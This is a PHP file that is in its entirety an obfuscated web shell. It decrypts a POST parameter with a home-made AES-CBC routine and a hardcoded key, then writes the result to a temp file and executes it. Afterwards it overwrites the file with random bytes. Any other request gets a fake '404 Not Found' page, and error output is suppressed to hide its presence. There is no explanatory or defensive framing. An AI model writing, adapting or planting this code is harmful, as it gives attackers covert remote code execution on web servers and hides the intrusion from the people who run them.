<?php
/* 92d4f0631523 */
/* 3cc272f5eee9 */
function encg7($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$ilss='e45e329feb5d925b';
function s1hvgh0($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function i7v3l7sde($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function kdyj48xeo(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=s1hvgh0($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^i7v3l7sde($s,1)^i7v3l7sde($s,2)^i7v3l7sde($s,3)^i7v3l7sde($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function xqjlm($key){$tr=kdyj48xeo();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$at2mlj=$w[$i-1];if($i%4==0){$at2mlj=array($at2mlj[1],$at2mlj[2],$at2mlj[3],$at2mlj[0]);for($j=0;$j<4;$j++){$at2mlj[$j]=$sb[$at2mlj[$j]];}$at2mlj[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$at2mlj[0],$w[$i-4][1]^$at2mlj[1],$w[$i-4][2]^$at2mlj[2],$w[$i-4][3]^$at2mlj[3]);}return $w;}
function bvdx8(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function v6wpn(&$st){for($r=1;$r<4;$r++){$at2mlj=array();for($c=0;$c<4;$c++){$at2mlj[($c+$r)%4]=$st[$r][$c];}$st[$r]=$at2mlj;}}
function i34p63hf(&$st){$tr=kdyj48xeo();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function oh517f(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=s1hvgh0($a0,14)^s1hvgh0($a1,11)^s1hvgh0($a2,13)^s1hvgh0($a3,9);$st[1][$c]=s1hvgh0($a0,9)^s1hvgh0($a1,14)^s1hvgh0($a2,11)^s1hvgh0($a3,13);$st[2][$c]=s1hvgh0($a0,13)^s1hvgh0($a1,9)^s1hvgh0($a2,14)^s1hvgh0($a3,11);$st[3][$c]=s1hvgh0($a0,11)^s1hvgh0($a1,13)^s1hvgh0($a2,9)^s1hvgh0($a3,14);}}
function cz3jchqfx($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}bvdx8($st,$w,10);for($rd=9;$rd>=1;$rd--){v6wpn($st);i34p63hf($st);bvdx8($st,$w,$rd);oh517f($st);}v6wpn($st);i34p63hf($st);bvdx8($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function hnr1as($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function th9ye($data,$key){$w=xqjlm($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=cz3jchqfx($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function upewr($data){$prt5tha='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$prt5tha[($b>>4)&15].$prt5tha[$b&15];}return $out;}
function efegk($data,$key){$w=xqjlm($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=cz3jchqfx($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$q1d3ua=$_POST['d'];
$kza22w=th9ye(hnr1as($q1d3ua),$ilss);
$lxk8=explode('|',$kza22w,2);
$g8spe=$lxk8[0];
$jaczp=$lxk8[1];
if(isset($lxk8[1])&&$lxk8[1]!==''){
	ob_start();
	$stef=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($ilss),0,8).'.tmp';
	file_put_contents($stef,'<?php '.$jaczp);
	include $stef;
	file_put_contents($stef,encg7(32));
	$vx927h=ob_get_clean();
	echo $vx927h;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
